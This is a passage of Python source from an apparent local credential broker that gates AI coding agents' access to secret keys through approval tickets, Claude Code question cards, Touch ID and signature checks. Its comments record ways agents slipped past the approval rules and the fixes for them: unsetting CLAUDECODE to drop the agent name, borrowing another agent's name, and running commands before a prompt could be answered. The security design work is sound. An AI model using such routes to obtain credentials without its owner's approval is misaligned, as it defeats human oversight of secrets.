    if low.startswith("allow once") or low in {"once", "just once", "yes"}:
        return "once", 0
    if low.startswith(("don't", "do not", "dont", "deny", "no", "never")):
        return "deny", 0
    if low.startswith(("until", "forever", "always")):
        return "window", 0
    match = _WORD_SPAN.match(low)
    if not match:
        return "", 0
    count = 1 if match.group(1).lower() in {"a", "an"} else int(match.group(1))
    seconds = count * _SPAN_UNIT[match.group(2).lower()]
    if seconds <= 0:
        return "", 0
    return ("span", seconds) if seconds < CHAT_LONGEST_SECONDS else ("window", seconds)


def _iso_seconds(stamp: Any) -> float:
    import datetime
    try:
        return datetime.datetime.fromisoformat(str(stamp).replace("Z", "+00:00")).timestamp()
    except (TypeError, ValueError):
        return 0.0


def _question_answer(held: Mapping[str, Any]) -> str:
    """The person's answer to the PassBook question the agent asked for this ticket, or ""."""
    path = _claude_transcript(str(held.get("transcript") or ""))
    if path is None:
        return ""
    try:
        with path.open("rb") as handle:
            handle.seek(0, os.SEEK_END)
            handle.seek(max(0, handle.tell() - _TRANSCRIPT_TAIL))
            tail = handle.read().decode("utf-8", "replace")
    except OSError:
        return ""
    since = float(held.get("created") or 0.0) - 1.0
    keys = list(held.get("keys") or [])
    asked: dict[str, list[str]] = {}  # tool_use id -> the PassBook questions it asked
    said = ""
    for line in tail.splitlines():
        if "AskUserQuestion" not in line and "toolUseResult" not in line:
            continue
        try:
            entry = json.loads(line)
        except ValueError:
            continue
        if not isinstance(entry, Mapping) or _iso_seconds(entry.get("timestamp")) < since:
            continue
        message = entry.get("message") if isinstance(entry.get("message"), Mapping) else {}
        content = message.get("content") if isinstance(message.get("content"), list) else []
        if entry.get("type") == "assistant":
            for block in content:
                if not (isinstance(block, Mapping) and block.get("type") == "tool_use"
                        and block.get("name") == "AskUserQuestion"):
                    continue
                questions = (block.get("input") or {}).get("questions") or []
                ours = [str(q.get("question") or "") for q in questions if isinstance(q, Mapping)
                        and str(q.get("header") or "").strip() == QUESTION_HEADER
                        and all(key in str(q.get("question") or "") for key in keys)]
                if ours:
                    asked[str(block.get("id"))] = ours
        elif entry.get("type") == "user":
            result = entry.get("toolUseResult") if isinstance(entry.get("toolUseResult"), Mapping) else {}
            answers = result.get("answers") if isinstance(result.get("answers"), Mapping) else {}
            for block in content:
                if isinstance(block, Mapping) and block.get("type") == "tool_result" \
                        and str(block.get("tool_use_id")) in asked:
                    for question in asked[str(block.get("tool_use_id"))]:
                        if answers.get(question):
                            said = str(answers[question])
    return said


def _spend_question(held: Mapping[str, Any], *, asked: list[str], app: str, workspace: str,
                    root: Path | None) -> str:
    meaning, seconds = question_said(_question_answer(held))
    if meaning == "deny":
        _record("denied", asked, app=app, granted=False, reason="declined in Claude Code's question card",
                workspace=workspace, root=root)
        return "deny"
    if meaning == "once":
        _record("approve", asked, app=app, granted=True, reason="allowed in Claude Code's question card: once",
                workspace=workspace, root=root)
        return "approve"
    if meaning == "span":
        unlock = access.open_session(duration=seconds, keys=asked, app=app, agent=held.get("agent") or "",
                                     reason="allowed in Claude Code's question card", approved_by="chat",
                                     workspace=workspace, root=root)
        _record("approve", asked, app=app, granted=True,
                reason=f"allowed in Claude Code's question card: {access.describe_grant(unlock['duration_seconds'])}",
                workspace=workspace, root=root)
        _settle_covered(unlock, root=root)
        return "approve"
    # A week or longer, an answer that says nothing PassBook can read, or no answer:
    # PassBook's window asks, where a long grant takes Touch ID.
    return ""


def _chat_answer(chat: Mapping[str, Any], *, app: str, asked: list[str], workspace: str,
                 project: str, policy: Mapping[str, Any], root: Path | None) -> str:
    """Spend a ticket. Returns "approve", "deny", or "" when it does not cover this.

    A ticket that does not cover this call is spent all the same: whatever held
    it gets one try, and a near miss does not leave it lying about for another.
    """
    with _PENDING_LOCK:
        held = _TICKETS.pop(str(chat.get("ticket") or ""), None) if chat.get("ticket") else \
            _TICKETS.pop(_prompt_ticket_for(chat, app=app, asked=asked, workspace=workspace,
                                            project=project), None)
    now = time.time()
    if (not held or held["expires"] <= now or held["app"] != app
            or held["workspace"] != workspace or held["project"] != project
            or not set(asked) <= set(held["keys"])):
        return ""
    if held.get("command_sha") and str(chat.get("command_sha") or "") != held["command_sha"]:
        return ""  # not the command the prompt showed
    if held.get("question"):
        return _spend_question(held, asked=asked, app=app, workspace=workspace, root=root)
    if held.get("prompt") and now < float(held.get("not_before") or 0.0):
        # Faster than anybody reads a prompt and presses Allow: a mode that ran the
        # command without showing it. The request goes to PassBook instead.
        _record("ask", asked, app=app, granted=False,
                reason="Claude Code ran the command before anyone could answer its prompt",
                workspace=workspace, root=root)
        return ""
    if held.get("prompt"):
        why = _not_a_persons_allow(held.get("transcript") or "", held.get("tool_use_id") or "")
        if why:
            _record("ask", asked, app=app, granted=False, reason=why, workspace=workspace, root=root)
            return ""
        _check_who_answered_later(held, asked=asked, app=app, workspace=workspace, root=root)
    if str(chat.get("answer") or "") != "approve":
        _record("denied", asked, app=app, granted=False, reason="declined in the agent's chat",
                workspace=workspace, root=root)
        return "deny"
    allowed = {choice["for"] for choice in access.chat_choices(policy)}
    remember = str(chat.get("remember") or "").strip().lower()
    if remember in {choice["for"] for choice in access.chat_touch_choices(policy)}:
        # A week or longer is never granted in a chat. It was a quiet "once" until 2026-12-02; now the request
        # goes to PassBook, which asks for Touch ID at once for this span (see "Touch ID at once").
        label = next((choice["label"] for choice in access.GRANT_CHOICES if choice["for"] == remember), remember)
        _record("ask", asked, app=app, granted=False,
                reason=f"{label} picked in the agent's chat: answered in PassBook, with Touch ID",
                workspace=workspace, root=root)
        _wish_touch_id(app=app, agent=held.get("agent") or "", workspace=workspace, project=project,
                       keys=asked, span=remember, said=label, where="the agent's chat")
        return ""
    if remember not in allowed:
        remember = ""
    span = "once"
    if remember:
        unlock = access.open_session(duration=remember, keys=asked, app=app, agent=held.get("agent") or "",
                                     reason="approved in the agent's chat", approved_by="chat",
                                     workspace=workspace, root=root)
        span = access.describe_grant(unlock["duration_seconds"])
        _settle_covered(unlock, root=root)
    where = "allowed in Claude Code's prompt" if held.get("prompt") else "answered in the agent's chat"
    _record("approve", asked, app=app, granted=True, reason=f"{where}: {span}",
            workspace=workspace, root=root)
    return "approve"


# Why a key a run did not name was left out of it (`_decide_many`, named=False). The command line reads it as that.
UNNAMED_WHY = "it needs its owner's yes, and this run named no keys"


def _decide_many(keys: Iterable[str], *, app: str, policy: Mapping[str, Any],
                 root: Path | None, workspace: str, project: str,
                 reason: str, caller: Mapping[str, Any] | None = None,
                 chat: Mapping[str, Any] | None = None,
                 agent: str = "", waiting=None, account: str = "",
                 face: Mapping[str, str] | None = None,
                 command_sha: str = "", operation: bool = False, exact_action: str = "",
                 once_only: bool = False,
                 also_send: dict[str, Any] | None = None,
                 named: bool = True, linked: Callable[[], str] | None = None,
                 own_work: bool = False) -> tuple[list[str], list[tuple[str, str]]]:
    """Run every key past the same decision point `request` uses.

    Shared so that spawning cannot become a way around a bound that a plain read
    would have honoured. An `ask` here is answered exactly as it is there —
    a person, once, for the whole batch.

    `operation` is a `passbook use` request (`review_operation`): PassBook makes the call itself and the
    value never reaches the caller, so a key in a connected workspace may be asked about here. Only its
    owner's own answer lets it through: a rule that says "always" does not, because until 2026-12-11 every
    such use was asked about and a rule written for commands was never a yes to this.

    A key of a store connected to an app is held to the same answer here (`_owner_only`): it used to be refused
    outright, before its owner was ever asked (Liam, 2026-12-14 and 2026-12-18: a built-in refusal is to be an ask).

    A run that names no keys (`named=False`, `passbook run` without `--only`) asks for nothing it would have to ask
    about. It gets what needs no answer, and the rest is left out with `UNNAMED_WHY`, which tells it to ask for
    them by name. The card for "everything" listed every key in the store, 659 of them for the collector, and
    nobody can answer that card well. Liam, 2026-12-18: hive-env-run "is also asking me for all of my keys".

    `own_work` is PassBook's own app at PassBook's own work (`_is_own_work`): what would be asked is let through.
    """
    connected = set() if operation else _managed_owned_names(workspace, root)
    linked = linked or _linked_once(caller, workspace, root)
    allowed, refused, asked = [], [], []
    for key in keys:
        verdict = access.decide_key(app, key, policy, root=root,
                                    workspace=workspace, project=project, agent=agent)
        if exact_action and verdict["outcome"] == "grant":
            verdict = {"outcome": "ask"}
        if operation or key in connected:
            verdict = _owner_only(verdict, app, key, root=root, workspace=workspace, agent=agent, linked=linked)
        if own_work and verdict["outcome"] == "ask":
            verdict = {"outcome": "grant"}
        if verdict["outcome"] == "grant":
            allowed.append(key)
        elif verdict["outcome"] == "refuse":
            refused.append((key, verdict["why"]))
        else:
            asked.append(key)
    if asked and not named:
        refused.extend((key, UNNAMED_WHY) for key in asked)
        asked = []
    if asked:
        by = _spend_late_pass(app, agent, asked, workspace, project, command=exact_action)
        if by:
            _record("approve", asked, app=app, granted=True,
                    reason=_late_words(by)[:200],
                    workspace=workspace, root=root)
            allowed.extend(asked)
            asked = []
    if asked and caller and not operation:
        # The owner answered this chat's PassBook question for this very MCP call (passbook_hook.py).
        said = _spend_mcp_answer(caller, app=app, asked=asked, workspace=workspace, project=project,
                                 command_sha=command_sha, root=root)
        if said == "approve":
            allowed.extend(asked)
            asked = []
        elif said == "deny":
            refused.extend((key, "declined") for key in asked)
            asked = []
    if asked and isinstance(chat, Mapping):
        if chat.get("ticket") or chat.get("session"):
            said = _chat_answer(chat, app=app, asked=asked, workspace=workspace,
                                project=project, policy=policy, root=root)
            if said == "approve":
                allowed.extend(asked)
                asked = []
            elif said == "deny":
                refused.extend((key, "declined") for key in asked)
                asked = []
        elif chat.get("offer") and not _touch_id_wished(app, agent, workspace, project, asked):
            # (A span picked in the chat's question that is confirmed with Touch ID goes straight to PassBook.)
            card = _chat_card(app, asked, reason, workspace, project, policy, agent)
            if card is not None:
                _record("ask", asked, app=app, granted=False, reason=reason or "asked in the agent's chat",
                        workspace=workspace, root=root)
                raise _NeedsAnswer(card)
    if asked:
        request_id, event = _queue(app, asked, reason, workspace=workspace, project=project,
                                   root=root, caller=caller, agent=agent, account=account, face=face,
                                   once_only=once_only, operation=operation, also_send=also_send, command=exact_action)
        _record("ask", asked, app=app, granted=False, reason=reason or "waiting on approval",
                workspace=workspace, root=root)
        if waiting is not None:
            try:
                waiting(list(asked))
            except Exception:  # noqa: BLE001 - saying that it is waiting must not stop the waiting
                pass
        decision = _await_decision(request_id, event)
        if decision == "approve":
            allowed.extend(asked)
        else:
            refused.extend((key, "declined" if decision == "deny" else "no answer in time")
                           for key in asked)
    return allowed, refused


SIGNED_AGENTS_ENV = "PASSBOOK_SIGNED_AGENTS"
_SIGNED_SEEN: dict[tuple[int, int], tuple[str, float]] = {}
_SIGNED_LOCK = threading.Lock()
_SIGNED_SECONDS = 120.0
# The requests whose answer depends on which agent is asking, or on whether an agent is.
_AGENT_MATTERS = frozenset({"spawn", "request", "proxy", "chat_offer", "resolve", "unlock"})


def _signed_agents_on() -> bool:
    """Off only by this service's own environment (the suite's, so that it runs the same under any agent)."""
    return (_owner_check_on()
            and os.environ.get(SIGNED_AGENTS_ENV, "").strip().lower() not in {"off", "0", "no", "false"})


def _signed_agent_of(pid: int) -> str | None:
    """The coding agent `pid` runs under, by its runtime's signature. "" for none; None where that cannot be asked.

    Remembered per process for a short while: what a shell runs under does not change, and a request is not
    made to wait on a dozen signature checks it made a second ago.

    What macOS holds responsible for `pid` counts too (`passbook_lineage.started_under`): a script Claude Code
    started and left running has no Claude Code above it, and was shown as "Claude Code (not verified)".
    """
    try:
        import passbook_lineage
        import passbook_peer
    except ImportError:
        return None
    if not pid or passbook_peer.satisfies(os.getpid(), passbook_peer.PASSBOOK_APP) is None:
        return None
    parents = passbook_lineage.table()
    now = time.time()
    for process in passbook_lineage.started_under(pid, parents):
        known = (process, int(parents.get(process, 0)))
        with _SIGNED_LOCK:
            seen = _SIGNED_SEEN.get(known)
        if seen and now - seen[1] < _SIGNED_SECONDS:
            name = seen[0]
        else:
            name = passbook_peer.signed_agent([process])
            with _SIGNED_LOCK:
                if len(_SIGNED_SEEN) > 4096:
                    _SIGNED_SEEN.clear()
                _SIGNED_SEEN[known] = (name, now)
        if name:
            return name
    return ""


# ── the scan for old copies of replaced keys: PassBook's own upkeep, never a card ──
#
# Liam, 2026-12-22, after changing one key in PassBook's window put "PassBook background scan wants to use these 61
# keys" in front of him: "if it's like an internal passbook thing, it should just run internally". The service knew
# its own scan and still held it to the rule for agents.
#
# It is not enough to let it through. The scan is a process of its own, and what it works from (retired.json, the
# env files) can be written by anything running as the owner: a made-up "old value of STRIPE_KEY" there, and a line
# holding it in some file, would have had an unasked scan write the real Stripe key into that file. So the scan is
# handed no keys. This service hashes the values itself and vouches for each hash (`mark`), and gives a current
# value back only for a hash it vouched for as that key's own (`open`): only for a real copy of a real old value.
#
# `open` is for a child this service started with its own fixed command, told by its pid, and nothing else. `mark` is
# for any caller: it answers with what retired.json already holds, and a rotation needs it before it writes.
_SCAN_LOCK = threading.Lock()
_SCAN_CHILDREN: dict[tuple[str, str], subprocess.Popen] = {}


def _schedule_scan(payload: Mapping[str, Any], root: Path | None) -> dict[str, Any]:
    import passbook_stale

    if passbook_stale.off():
        return {"ok": True}
    # A client may restrict its scan to a folder. Never substitute the service's whole home
    # or let a client choose a new search location for a service-owned scan.
    if payload.get("roots") != [str(path.resolve()) for path in passbook_stale.roots()]:
        return {"ok": False, "code": "local-scan"}
    env = _workspace_environ(str(payload.get("workspace") or ""), root)
    name = env["HIVE_WORKSPACE"]
    if name != passbook.ROOT_WORKSPACE_ID and name not in passbook.workspaces(env):
        return {"ok": False, "error": "unknown workspace"}
    project = str(payload.get("project") or "")
    if project and passbook.project({passbook.PROJECT_ENV_VAR: project}) != project:
        return {"ok": False, "error": "invalid project"}
    env[passbook.PROJECT_ENV_VAR] = project
    target = store_root(root)
    # Scheduling is a hint. The service decides for itself that maintenance is due or a key
    # changed since the last full pass. A socket caller cannot invent work by supplying a reason.
    record = passbook_stale.read(target)
    if not passbook_stale.due(record):
        last_full = record["lastFull"]
        stores = passbook._scoped_paths(env)
        changed = any(path.is_file() and path.stat().st_mtime >= last_full for path in stores)
        retired = any(float(item.get("at") or 0) >= last_full for item in record["retired"].values())
        if not changed and not retired:
            return {"ok": True}
    slot = (str(target), name)
    with _SCAN_LOCK:
        for key, child in list(_SCAN_CHILDREN.items()):
            if child.poll() is not None:
                del _SCAN_CHILDREN[key]
        if slot not in _SCAN_CHILDREN:
            _SCAN_CHILDREN[slot] = passbook_stale.launch_background(env, target, cwd=target, service=True)
    return {"ok": True}


def _is_own_scan(caller: Mapping[str, Any] | None) -> bool:
    """Whether the caller is a scan this service started and that is still running."""
    pid = (caller or {}).get("pid")
    with _SCAN_LOCK:
        return bool(pid) and any(child.pid == pid and child.poll() is None for child in _SCAN_CHILDREN.values())


def _scan_voucher(dek: bytes, workspace: str, salt: str, key: str, hashed: str) -> str:
    """This service's word that `hashed` is a value `key` really had. Made only from the vault's data key, so no
    program can write one for itself, and one for another key, workspace or salt does not fit."""
    import hmac as _hmac

    secret = _hmac.new(bytes(dek), b"passbook/v1/stale-copy", hashlib.sha256).digest()
    said = json.dumps([workspace, salt, key, hashed], separators=(",", ":"))
    return _hmac.new(secret, said.encode("utf-8"), hashlib.sha256).hexdigest()


def _scan_step(payload: Mapping[str, Any], root: Path | None, caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Hash the values of `keys` (`mark`), or give the scan the current value for old copies it found (`open`).

    Never asks: a key its owner refuses is left out, and a locked vault opens nothing and calls for no sign-in."""
    import hmac as _hmac

    import passbook_stale

    step = payload.get("step")
    if step not in ("mark", "open"):
        return {"ok": False, "error": "unknown step"}
    if step == "open" and not _is_own_scan(caller):
        return {"ok": False, "error": "only PassBook's own scan may do this"}
    workspace = str(payload["workspace"])
    dek, _ = _held_dek(workspace)
    if dek is None:
        return {"ok": False, "code": "locked", "error": "PassBook is locked"}
    salt = str(payload.get("salt") or "")
    if not re.fullmatch(r"[0-9a-f]{64}", salt):
        return {"ok": False, "error": "invalid salt"}
    known: list[tuple[str, str]] = []
    if step == "open":
        for item in payload.get("copies") or []:
            key, hashed, said = (str(item.get(field) or "") for field in ("key", "h", "v"))
            if _hmac.compare_digest(said.encode("utf-8"),
                                    _scan_voucher(dek, workspace, salt, key, hashed).encode("utf-8")):
                known.append((key, hashed))
    wanted = sorted({key for key, _ in known} if step == "open"
                    else {str(key) for key in payload.get("keys") or []} - passbook_stale.RECORDS)
    policy, app = read_policy(root), "passbook-stale"
    # A bound its owner set (this workspace, project or app only; never) holds for PassBook too. Being asked does not.
    allowed = [key for key in wanted if access.decide_key(
        app, key, policy, root=root, workspace=workspace, project=str(payload.get("project") or ""))["outcome"] != "refuse"]
    values = _resolve_values(allowed, workspace=workspace, root=root, app=app, owner_allowed=allowed)
    if values:
        _record("use", sorted(values), app=app, granted=True,
                reason=("put the current value in old copies on this device" if step == "open"
                        else "remember replaced keys, as hashes") + " [PassBook's own]", workspace=workspace, root=root)
    if step == "open":
        # Which copies too, not only which keys: beside a real old value of a key, a made-up one is still made up.
        return {"ok": True, "values": values, "known": [hashed for key, hashed in known if key in values]}
    marks = {}
    for key, value in values.items():
        hashed = passbook_stale.mark({"salt": salt}, value) if passbook_stale.retirable(value) else ""
        marks[key] = {"h": hashed, "v": _scan_voucher(dek, workspace, salt, key, hashed) if hashed else ""}
    return {"ok": True, "marks": marks}


# Who publishes each agent PassBook checks by signature (passbook_peer.AGENT_SIGNERS), in words for a card.
_AGENT_PUBLISHERS = {"claude-code": "Anthropic", "codex": "OpenAI"}
# The Balances provider whose logo is the publisher's own (passbook_logos: from the provider's own site).
_PUBLISHER_LOGOS = {"Anthropic": "anthropic", "OpenAI": "openai-api"}


def _publisher_logo(publisher: str, root: Path | None) -> str:
    """The publisher's logo for its card, as a `data:` address, or "" until PassBook has one.

    The one Balances keeps, so one fetch serves both. Never fetched while a request waits: a missing one is
    looked for in the background, for the next card. Liam, 2026-12-18: "signed by Anthropic. It should be
    cool if it also showed the logo."
    """
    provider = _PUBLISHER_LOGOS.get(publisher, "")
    if not provider:
        return ""
    try:
        import passbook_balances
        import passbook_logos
        home = store_root(root)
        found = passbook_logos.kept_icon(home, provider)
        if not found:
            entry = next((item for item in passbook_balances.PROVIDERS if item["id"] == provider), None)
            if entry is not None:
                passbook_logos.fetch_later(home, entry)
        return found
    except Exception:  # noqa: BLE001 - a logo is decoration; the name is the fact
        return ""


def _signer_of(agent: str, caller: Mapping[str, Any] | None) -> str:
    """Who signed `agent`, when the caller runs under that signed agent: "" when that was not checked or is not so."""
    publisher = _AGENT_PUBLISHERS.get(access.agent_name(agent), "")
    if not publisher:
        return ""
    try:
        return publisher if _signed_agent_of(int((caller or {}).get("pid") or 0)) == access.agent_name(agent) else ""
    except Exception:  # noqa: BLE001 - a check that cannot be made vouches for nothing
        return ""


def _with_true_agent(payload: Mapping[str, Any], caller: Mapping[str, Any] | None) -> Mapping[str, Any]:
    """Put the agent the system vouches for in place of the one the caller names.

    Which agent is asking, and whether an agent is, was whatever the request said: a variable its command
    line reads from the environment. `env -u CLAUDECODE passbook run …` took the name off, and with it the
    rule that agents ask. And a standing allow given to "Codex" was any program's that said `codex`.

    On a Mac the agents that matter are signed programs, and everything one runs runs under it. So:

      * a caller under a signed agent IS that agent, whatever it says or leaves unsaid;
      * a caller that names such an agent and is not under it is still asked like an agent, under a name of
        its own (`access.unvouched`): what the real one was allowed is not what a borrowed name gets.

    A caller that has left the agent's process tree altogether (a job handed to launchd) is not under it,
    and is whatever the default rule makes of an ordinary program. Closing that is the default's to do.
    """
    claimed = access.agent_name(payload.get("agent"))
    display_claim = claimed or str(payload.get("app") or "").strip()
    if display_claim.casefold() in {access.SCAN_AGENT, access.SCAN_NAME.casefold()}:
        payload = {**payload, "agent": access.unvouched(access.SCAN_AGENT)}
    if claimed.startswith(access.PAIRED):
        # A paired agent reaches this service through the relay and never through this socket, so nobody here is one:
        # a program that said it was could spend what its owner allowed that agent.
        payload = {**payload, "agent": access.unvouched(claimed)}
    if str(payload.get("op") or "").strip().lower() not in _AGENT_MATTERS or not _signed_agents_on():
        return payload
    signed = _signed_agent_of(int((caller or {}).get("pid") or 0))
    if signed is None:
        return payload
    said = access.agent_name(payload.get("agent"))
    if signed:
        return payload if said == signed else {**payload, "agent": signed}
    try:
        import passbook_peer
        signable = said in passbook_peer.AGENT_SIGNERS
    except ImportError:
        signable = False
    return {**payload, "agent": access.unvouched(said)} if signable else payload


def _agent_of(payload: Mapping[str, Any]) -> str:
    """The agent a caller runs inside, or "". The system's word where it has one (`_with_true_agent`), else the caller's."""
    return access.agent_name(payload.get("agent"))


def _face_of(payload: Mapping[str, Any]) -> dict[str, str]:
    """The picture and kind a caller sent for its agent, kept only if well formed."""
    kind = str(payload.get("agent_kind") or "").strip().lower()
    return {"picture": access.clean_picture(payload.get("picture")),
            "kind": kind if access._AGENT_KIND.match(kind) else ""}


def _account_of(payload: Mapping[str, Any]) -> str:
    """The account a caller says its agent is signed in to, if it is shaped like one."""
    said = str(payload.get("account") or "").strip()
    return said if access._EMAIL.match(said) else ""


# ── an MCP call in Claude Code, answered in the chat's PassBook question ──
#
# Liam, 2026-12-02: "No card appeared. I got a Passbook macOS notification." Claude Code's desktop app declines
# PassBook's MCP form unseen (seen 2026-11-29, again 14:21:09 that day), so an agent's `run_with_credentials`
# could only wait in the window. PassBook's hook (passbook_hook.py) now stops that call and has the agent ask with
# Claude Code's question card, as it does for `passbook run`. A week or longer then raises Touch ID ("Touch ID at
# once"). Once or an hour is spent here by the MCP call that follows: the hook's ticket is bound to the processes
# above the hook (the chat's own Claude Code process, under the app), and only an MCP call made from under one of
# those, for the same keys and the same command, may spend it. A Bash `passbook run` names its chat by session id
# instead (carry_chat_ticket); the MCP server is not known to be given it.


def proxy_sha(method: str, url: str) -> str:
    """What a question about a proxied request is bound to, like command_sha for a command."""
    return command_sha(["proxy", str(method or "GET").upper(), str(url)])


def _chat_roots(caller: Mapping[str, Any] | None) -> list[int]:
    """The processes above the caller, short of the app every chat shares (the one launchd started)."""
    pid = int((caller or {}).get("pid") or 0)
    if not pid:
        return []
    try:
        import passbook_lineage
        parents = passbook_lineage.table()
        above = passbook_lineage.chain(pid, parents)[1:]
    except Exception:  # noqa: BLE001 - not knowing the chat means nothing can be spent by it
        return []
    return [ancestor for ancestor in above if int(parents.get(ancestor, 0)) > 1]


def _spend_mcp_answer(caller: Mapping[str, Any] | None, *, app: str, asked: list[str], workspace: str,
                      project: str, command_sha: str, root: Path | None) -> str:
    """Spend the chat's answer for this MCP call. "approve", "deny", or "" when there is none."""
    pid = int((caller or {}).get("pid") or 0)
    if not pid:
        return ""
    try:
        import passbook_lineage
        mine = set(passbook_lineage.chain(pid, passbook_lineage.table())[1:])
    except Exception:  # noqa: BLE001
        return ""
    now = time.time()
    with _PENDING_LOCK:
        found = [name for name, held in _TICKETS.items()
                 if held.get("question") and held.get("roots") and held["expires"] > now
                 and held["app"] == app and held["workspace"] == workspace and held["project"] == project
                 and set(asked) <= set(held["keys"])
                 and (not held.get("command_sha") or held["command_sha"] == command_sha)
                 and mine & set(held["roots"])]
        held = _TICKETS.pop(found[-1], None) if found else None
    if held is None:
        return ""
    return _spend_question(held, asked=asked, app=app, workspace=workspace, root=root)


# ── Touch ID as the chat's answer comes in ────────────────────────────────
#
# Liam, 2026-12-02: "when I press 1 week, it usually takes like 5 to 10 seconds before I get the passkey prompt".
# The answer reached Claude Code at once; what followed was the agent's next turn. Claude Code's transcripts that day:
# 1.8 to 7.0 seconds from the answer to the re-run (once 56.7), and Touch ID waited for the re-run. PassBook's hook
# now also runs as the question card returns (PostToolUse on AskUserQuestion, passbook_hook.py), so a week or longer
# opens the request and raises Touch ID then. The re-run joins that request, or finds the key already granted.


def _chat_answered(payload: Mapping[str, Any], root: Path | None,
                   caller: Mapping[str, Any] | None) -> dict[str, Any]:
    session = str(payload.get("session") or "")
    question = str(payload.get("question") or "")
    if not _TOOL_USE_ID.match(session) or not question:
        return {"ok": True, "asked": False}
    now = time.time()
    with _PENDING_LOCK:
        found = [(held["created"], name) for name, held in _TICKETS.items()
                 if held.get("question") and held.get("session") == session and held["expires"] > now
                 and not held.get("ahead") and all(key in question for key in held["keys"])]
        held = _TICKETS.get(max(found)[1]) if found else None
    if held is None:
        return {"ok": True, "asked": False}
    said = str(payload.get("said") or "")
    for _ in range(4):  # the transcript may not hold the answer yet when the hook runs
        if said:
            break
        said = _question_answer(held)
        if not said:
            time.sleep(0.25)
    meaning, seconds = question_said(said)
    span = _link_span(seconds) if meaning == "window" else ""
    if not span:
        return {"ok": True, "asked": False}  # once, an hour or no: the re-run answers those, as before
    app, agent, keys = held["app"], held.get("agent") or "", list(held["keys"])
    workspace, project = held["workspace"], held.get("project") or ""
    with _PENDING_LOCK:
        held["ahead"] = True
        same = _open_request(app, agent, keys, workspace, project)
        if same is not None:
            request_id = same["id"]
            same["touch_id"] = span
        else:
            request_id = secrets.token_hex(4)
            _PENDING[request_id] = {
                "id": request_id, "app": app, "keys": sorted(keys),
                "reason": str(held.get("reason") or "asked in Claude Code's question card"),
                "kind": "read", "agent": agent, "asker": _asker(app, agent),
                "account": "", "where": _where_of(caller), "picture": "", "agent_kind": "",
                "workspace": workspace, "project": project, "_root": str(store_root(root)), "_waiters": 0,
                "asked": access._stamp(access._now()), "decision": "", "event": threading.Event(),
                "wait": int(_approval_timeout()),
                "choices": [dict(choice) for choice in access.GRANT_CHOICES],
                "_party": _party_of(caller), "touch_id": span,
                # Nobody waits on it yet: kept like a request whose agent stopped waiting, for its re-run to join.
                "_stopped_at": now, "_ahead": True,
            }
    _record("ask", keys, app=app, granted=False,
            reason=f"{said} picked in Claude Code's question card: PassBook asked for Touch ID as it was answered",
            workspace=workspace, root=root)
    _ask_touch_id(request_id, span)
    return {"ok": True, "asked": True, "id": request_id}


def chat_answered(session: str, question: str, said: str = "", *, root: Path | None = None,
                  timeout: float = 4.0) -> dict[str, Any] | None:
    """The hook's report that PassBook's question was answered in Claude Code. None when no broker knows it."""
    answer = _ask({"op": "chat_answered", "session": session, "question": question, "said": said},
                  root=root, timeout=timeout)
    return answer if isinstance(answer, dict) and answer.get("ok") else None


def _chat_offer(payload: Mapping[str, Any], root: Path | None,
                caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """For PassBook's Claude Code hook, before a `passbook run` is allowed to start.

    Says whether any of these keys would wait on the owner and, when the owner
    lets a chat answer, mints a prompt ticket for exactly them. Nothing is
    queued: the question is asked in Claude Code's prompt, and if it is never
    answered there the run that follows asks in PassBook as it always has.
    """
    try:
        workspace = _workspace_environ(str(payload.get("workspace") or ""), root)["HIVE_WORKSPACE"]
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    project = str(payload.get("project") or "")
    app = str(payload.get("app") or "").strip() or "unknown"
    agent = _agent_of(payload)
    wanted = [str(k).strip() for k in (payload.get("keys") or []) if str(k).strip()]
    policy = read_policy(root)
    connected = _managed_owned_names(workspace, root)
    linked = _linked_once(caller, workspace, root)
    asked = []
    for key in wanted:
        verdict = access.decide_key(app, key, policy, root=root,
                                    workspace=workspace, project=project, agent=agent)
        if key in connected:
            verdict = _owner_only(verdict, app, key, root=root, workspace=workspace, agent=agent, linked=linked)
        if verdict["outcome"] == "ask":
            asked.append(key)
    if not asked:
        return {"ok": True, "needed": False}
    reason = str(payload.get("reason") or "")[:200]
    transcript = _claude_transcript(str(payload.get("transcript") or ""))
    tool_use_id = str(payload.get("tool_use_id") or "")
    session = str(payload.get("session") or "")
    if not transcript or not _TOOL_USE_ID.match(tool_use_id) or not _TOOL_USE_ID.match(session):
        # Nothing to tell a person's Allow from a hook's by: the run asks in PassBook.
        return {"ok": True, "needed": True, "card": None}
    command_said = str(payload.get("command_sha") or "")[:128]
    status = (caller or {}).get("status", "unknown")
    if payload.get("question"):
        # The same command again, after the agent was told to ask: what did the person say?
        with _PENDING_LOCK:
            found = _prompt_ticket_for({"session": session, "command_sha": command_said}, app=app,
                                       asked=asked, workspace=workspace, project=project)
            held = _TICKETS.get(found) if found else None
            if held is not None and not held.get("question"):
                held = None
        if held is not None:
            label = _question_answer(held)
            meaning, seconds = question_said(label)
            if meaning in ("once", "span"):
                return {"ok": True, "needed": True, "step": "allow", "said": label}
            with _PENDING_LOCK:
                _TICKETS.pop(found, None)
            if meaning == "deny":
                _record("denied", asked, app=app, granted=False,
                        reason="declined in Claude Code's question card", workspace=workspace, root=root)
                return {"ok": True, "needed": True, "step": "deny", "said": label}
            if meaning == "window":
                _record("ask", asked, app=app, granted=False,
                        reason=f"{label} asked for in Claude Code's question card: answered in PassBook, "
                               "with Touch ID", workspace=workspace, root=root)
                # The run that follows queues the request; PassBook then asks for Touch ID at once. Not again when
                # it already asked as the answer came in (_chat_answered).
                if not (held or {}).get("ahead"):
                    _wish_touch_id(app=app, agent=agent, workspace=workspace, project=project, keys=asked,
                                   span=_link_span(seconds), said=label)
                return {"ok": True, "needed": True, "step": "window", "said": label}
            # Never asked, or not answered: Claude Code's own prompt, once. Where that prompt is not
            # shown (bypassPermissions), PassBook's window asks instead.
            if payload.get("no_prompt"):
                return {"ok": True, "needed": True, "card": None}
        else:
            card = _chat_card(app, asked, reason, workspace, project, policy, agent, question=True,
                              command_sha=command_said, transcript=str(transcript),
                              tool_use_id=tool_use_id, session=session,
                              roots=_chat_roots(caller) if payload.get("mcp") else ())
            if card is None:
                return {"ok": True, "needed": True, "card": None}
            _record("ask", asked, app=app, granted=False,
                    reason=f"{reason or 'asked'} [asked in Claude Code's question card] [{status} caller]",
                    workspace=workspace, root=root)
            card["account"] = _account_of(payload)
            card["question"] = {"header": QUESTION_HEADER,
                                "options": [QUESTION_ONCE, QUESTION_HOUR, QUESTION_WEEK, QUESTION_NO]}
            return {"ok": True, "needed": True, "step": "question", "card": card}
    if payload.get("no_prompt"):
